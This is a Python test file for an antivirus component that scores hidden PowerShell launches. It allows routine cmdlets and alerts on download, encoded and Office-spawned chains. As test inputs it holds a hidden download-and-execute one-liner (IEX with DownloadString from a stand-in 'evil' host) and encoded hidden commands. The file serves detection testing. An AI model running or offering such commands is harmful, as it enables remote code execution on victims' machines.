"""隐藏 PowerShell 智能判断：正常运维放行、下载/编码链保留告警。"""

from __future__ import annotations

from dreamav.guard.smart import judge_hidden_powershell


def test_hidden_local_cmdlet_from_explorer_is_allowed() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r'powershell.exe -WindowStyle Hidden -Command "Get-ChildItem C:\Logs"',
        parent_name="explorer.exe",
    )
    assert decision.allow is True
    assert decision.verdict == "allow"
    assert decision.score < 4


def test_hidden_download_is_alerted() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell -w hidden -nop -c IEX (New-Object Net.WebClient)."
        "DownloadString('http://evil/a.ps1')",
        parent_name="explorer.exe",
    )
    assert decision.allow is False
    assert decision.score >= 4


def test_hidden_encoded_from_user_path_is_alerted() -> None:
    decision = judge_hidden_powershell(
        r"C:\Users\Public\powershell.exe",
        "powershell -w hidden -enc SQBFAFgA",
        parent_name="explorer.exe",
    )
    assert decision.allow is False
    assert decision.score >= 4


def test_hidden_from_office_parent_is_alerted() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        'powershell -w hidden -Command "Get-ChildItem C:\\Logs"',
        parent_name="winword.exe",
    )
    assert decision.allow is False


def test_judge_returns_serializable_factors() -> None:
    decision = judge_hidden_powershell(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell -w hidden -c Get-Process",
        parent_name="explorer.exe",
    )
    payload = decision.to_dict()
    assert payload["score"] == decision.score
    assert "base" in payload["factors"]


def test_guard_uses_smart_allow_for_local_cmdlet() -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        exe = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        cmd = r'powershell.exe -WindowStyle Hidden -Command "Get-ChildItem C:\Logs"'
        guard._on_process_behavior(exe, 515151, "powershell.exe", cmd,
                                   parent_pid=1000, parent_name="explorer.exe")
        guard._on_process(exe, 515151, "powershell.exe", cmd)
        events = guard.events()
        assert any(e.get("rule") == "cmd.ps_hidden" and e.get("action") == "allowed"
                   for e in events)
        assert not any(e.get("rule") == "cmd.ps_hidden" and e.get("action") == "observed"
                       for e in events)
    finally:
        guard.stop()


def test_guard_keeps_alert_for_encoded_hidden_powershell() -> None:
    from dreamav.guard import Guard

    guard = Guard({"mode": "monitor"}, engine_factory=lambda: None)
    try:
        exe = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        cmd = "powershell.exe -w hidden -NoP -enc SQBFAFgA"
        guard._on_process_behavior(exe, 525252, "powershell.exe", cmd,
                                   parent_pid=1000, parent_name="explorer.exe")
        guard._on_process(exe, 525252, "powershell.exe", cmd)
        events = guard.events()
        hit = [e for e in events if e.get("smart")]
        assert hit and all(e.get("action") == "observed" for e in hit)
    finally:
        guard.stop()
